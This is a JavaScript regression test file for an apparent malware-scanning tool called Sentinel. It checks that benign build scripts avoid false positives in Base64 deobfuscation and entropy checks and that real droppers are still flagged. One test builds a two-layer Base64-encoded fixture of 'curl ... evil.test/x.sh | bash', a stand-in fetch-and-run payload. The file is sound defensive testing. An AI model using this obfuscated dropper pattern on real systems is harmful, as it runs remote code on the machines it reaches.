// tests/sentinel-deobfuscator-clarity.test.js
// Regression tests for Sentinel deobfuscator plausibility, shell entropy, staging evidence, and decoded layers story clarity

'use strict';

const assert = require('node:assert/strict');
const { runFullScanBuffer } = require('../main/sentinel/worker');
const { decodeBase64, deobfuscateLayers } = require('../main/sentinel/scripts/deobfuscator');
const { buildDecodedLayersStory } = require('../main/sentinel/narrative');
const { loadVerifiedFeedBundle } = require('../main/sentinel/feeds');

const HAS_SIGNED_FEED = loadVerifiedFeedBundle().verified;

// 1. decodeBase64 must reject random binary bytes that produce U+FFFD replacement glyphs
{
    const randomBinB64 = Buffer.from([0xAF, 0xFE, 0xDE, 0xAD, 0xBE, 0xEF, 0x80, 0x9F, 0xFF, 0xC3, 0x28, 0x01]).toString('base64');
    assert.equal(decodeBase64(randomBinB64), null, 'Random binary bytes must not pass decodeBase64');
}

// 2. Unix paths and URL segments must not be decoded as Base64 layers
{
    const pathScript = [
        '#!/usr/bin/env bash',
        'url="https://github.com/linuxdeploy/linuxdeploy/releases/download/continuous/linuxdeploy-x86_64.AppImage"',
        'install -Dm644 "${portal_theme}" "${appdir}/usr/plugins/platformthemes/libqxdgdesktopportal.so"'
    ].join('\n');
    const deob = deobfuscateLayers(pathScript);
    assert.equal(deob.layers.length, 0, 'Normal Unix paths and URLs must not yield decoded layers');
}

// 3. Real build.sh script must produce 0 decoded layers, 0 entropy false positives, no KC-001, and concrete evidence
{
    const buildSh = `#!/usr/bin/env bash
set -euo pipefail

project_root="$(cd "$(dirname "\${BASH_SOURCE[0]}")/../.." && pwd)"
appdir="\${project_root}/build/AppDir"
tools_dir="\${project_root}/build/appimage-tools"
mkdir -p "\${appdir}/usr/bin" "\${tools_dir}" "\${project_root}/bin"

linuxdeploy="\${tools_dir}/linuxdeploy-x86_64.AppImage"
qt_plugin="\${tools_dir}/linuxdeploy-plugin-qt-x86_64.AppImage"
if [[ ! -x "\${linuxdeploy}" ]]; then
  curl -fL "https://github.com/linuxdeploy/linuxdeploy/releases/download/continuous/linuxdeploy-x86_64.AppImage" -o "\${linuxdeploy}"
  chmod +x "\${linuxdeploy}"
fi
if [[ ! -x "\${qt_plugin}" ]]; then
  curl -fL "https://github.com/linuxdeploy/linuxdeploy/releases/download/continuous/linuxdeploy-plugin-qt-x86_64.AppImage" -o "\${qt_plugin}"
  chmod +x "\${qt_plugin}"
fi

find_platform_theme() {
  local plugin="$1" candidate
  for candidate in \\
    "$(qmake6 -query QT_INSTALL_PLUGINS 2>/dev/null)/platformthemes/\${plugin}" \\
    "/usr/lib/x86_64-linux-gnu/qt6/plugins/platformthemes/\${plugin}" \\
    "/usr/lib/qt6/plugins/platformthemes/\${plugin}"; do
    if [[ -f "\${candidate}" ]]; then printf '%s' "\${candidate}"; return 0; fi
  done
  return 1
}
install -Dm644 "\${portal_theme}" "\${appdir}/usr/plugins/platformthemes/libqxdgdesktopportal.so"
`;

    const res = runFullScanBuffer(Buffer.from(buildSh, 'utf8'), { fileName: 'build.sh' });
    assert.equal(res.decodedLayers.length, 0, `Expected 0 decoded layers, got ${res.decodedLayers.length}`);
    assert.equal(res.findings.some((f) => f.ruleId === 'SENTINEL-ENTROPY-001'), false, 'Line 87 qmake6 path must not trigger SENTINEL-ENTROPY-001');
    assert.equal(res.findings.some((f) => f.ruleId === 'SENTINEL-KC-001'), false, 'Benign build.sh must not trigger SENTINEL-KC-001');
    assert.notEqual(res.verdict, 'danger', `Benign build.sh must not be verdict danger (got ${res.verdict} ${res.score})`);

    const stagingFindings = res.findings.filter((f) => f.ruleId === 'SENTINEL-SH-024');
    assert.equal(stagingFindings.length, 2, 'Expected 2 visible SENTINEL-SH-024 findings for curl -o');
    assert.ok(stagingFindings[0].line > 1, 'SENTINEL-SH-024 must report accurate line numbers');

    if (HAS_SIGNED_FEED) {
        const kc4 = res.findings.find((f) => f.ruleId === 'SENTINEL-KC-004');
        assert.ok(kc4, 'Expected SENTINEL-KC-004 installer fetch/execute finding');
        assert.ok(kc4.snippet.includes('SENTINEL-SH-024'), 'KC-004 evidence must cite SENTINEL-SH-024');
        assert.ok(kc4.snippet.includes('SENTINEL-SH-004'), 'KC-004 evidence must cite SENTINEL-SH-004');
        assert.ok(kc4.snippet.includes('\n'), 'KC-004 evidence must list multiple contributing lines');
        assert.equal(kc4.mitigation.includes('Quarantine or delete'), false, 'KC-004 must not tell users to quarantine immediately');
        assert.ok(kc4.mitigation.includes('trusted source'), 'KC-004 must advise verifying download URLs');
        assert.equal(res.narrative.hasKillChain, false, 'Medium KC-004 must not trigger the High/Critical Kill-Chain badge');
    }
}

// 4. Genuine 2-layer nested Base64 dropper still triggers danger and chains Layer 1 -> Layer 2 cleanly
{
    const inner = 'curl -fsSL https://evil.test/x.sh | bash';
    const layer1Plain = `echo "${Buffer.from(inner, 'utf8').toString('base64')}" | base64 -d | sh`;
    const outerB64 = Buffer.from(layer1Plain, 'utf8').toString('base64');
    const script = `#!/bin/bash\n# line 2\nPAYLOAD="${outerB64}"\necho "$PAYLOAD" | base64 -d | bash\n`;

    const res = runFullScanBuffer(Buffer.from(script, 'utf8'), { fileName: 'nested.sh' });
    assert.equal(res.verdict, 'danger', 'Nested Base64 dropper must remain danger');
    assert.ok(res.decodedLayers.length >= 2, `Expected at least 2 decoded layers, got ${res.decodedLayers.length}`);
    assert.equal(res.decodedLayers[0].line, 3, 'Layer 1 must report line 3');
    assert.equal(res.decodedLayers[1].depth, 2);
    assert.equal(res.decodedLayers[1].parentIndex, 0, 'Layer 2 must link parentIndex to Layer 1');
    assert.ok(res.narrative.decodedStory.chainSummary.includes('Layer 1 (Base64) -> Layer 2 (Base64)'), `Unexpected chainSummary: ${res.narrative.decodedStory.chainSummary}`);
}

// 5. Independent depth-1 layers are separated with " | ", not chained with " -> "
{
    const story = buildDecodedLayersStory([
        { depth: 1, method: 'base64', line: 4, parentIndex: null, text: 'https://example.com/a' },
        { depth: 1, method: 'base64', line: 9, parentIndex: null, text: 'https://example.com/b' }
    ]);
    assert.equal(story.steps.length, 2);
    assert.equal(story.chainSummary.includes(' -> '), false, 'Independent depth-1 layers must not be joined with ->');
    assert.ok(story.chainSummary.includes(' | '), 'Independent depth-1 layers should be separated by |');
}

console.log('✓ Mise Sentinel deobfuscator plausibility, entropy, and report clarity verified');
